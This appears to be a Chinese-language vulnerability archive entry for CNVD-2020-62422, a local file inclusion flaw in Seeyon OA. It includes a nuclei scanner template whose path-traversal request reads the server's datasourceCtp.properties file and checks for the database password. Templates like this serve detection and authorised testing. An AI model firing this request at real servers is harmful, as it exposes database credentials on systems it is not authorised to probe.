---
title: 'CNVD-2020-62422: Seeyon - Local File Inclusion'
cve: ''
severity: 中危
type: ''
vendor: 致远
product: Seeyon
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-62422.yaml
biupoc_url: https://poc.biu.life/ti/SgzR_nRyhmofDZS5hmmrhFCl6mJ11jSfIlGcoKSqRtD_aivQqj0JNRjHft8YiHejL8O6mv2nRMmUfvrL9ySjRFd8cScm0Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-62422.yaml
- https://s4e.io/tools/seeyon-local-file-inclusion-cnvd-2020-62422
- https://github.com/ping-0day/templates/blob/main/CNVD-2020-62422.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Seeyon-File-Read-(CNVD-2020-62422).json
- https://www.cnblogs.com/pursue-security/p/17677119.html
- https://qkl.seebug.org/vuldb/ssvid-99114
- https://blog.csdn.net/qq_41617034/article/details/117927989
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
---

# CNVD-2020-62422: Seeyon - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SgzR_nRyhmofDZS5hmmrhFCl6mJ11jSfIlGcoKSqRtD_aivQqj0JNRjHft8YiHejL8O6mv2nRMmUfvrL9ySjRFd8cScm0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Seeyon
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon is vulnerable to local file inclusion.

## PoC

```yaml
id: CNVD-2020-62422

info:
  name: Seeyon - Local File Inclusion
  author: pikpikcu
  severity: medium
  description: Seeyon is vulnerable to local file inclusion.
  reference:
    - https://blog.csdn.net/m0_46257936/article/details/113150699
  metadata:
    max-request: 1
  tags: cnvd,cnvd2020,lfi,seeyon,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/seeyon/webmail.do?method=doDownloadAtt&filename=index.jsp&filePath=../conf/datasourceCtp.properties"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - "application/x-msdownload"
        condition: and

      - type: word
        part: body
        words:
          - "ctpDataSource.password"
        condition: and
# digest: 4a0a00473045022024f68e882f5ce5458c9d5c6cfaf675620db16953487709167b57ed0c1f3dcef7022100a828adfda52a69277e5858d1128f0c136370dca55d7a0f696ce1c910944f2ee6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2020-62422-seeyon-local-file-inclusion.yaml`](../../pocs/2025/2025_cnvd-2020-62422-seeyon-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-62422.yaml
- https://s4e.io/tools/seeyon-local-file-inclusion-cnvd-2020-62422
- https://github.com/ping-0day/templates/blob/main/CNVD-2020-62422.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Seeyon-File-Read-(CNVD-2020-62422).json
- https://www.cnblogs.com/pursue-security/p/17677119.html
- https://qkl.seebug.org/vuldb/ssvid-99114
- https://blog.csdn.net/qq_41617034/article/details/117927989
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
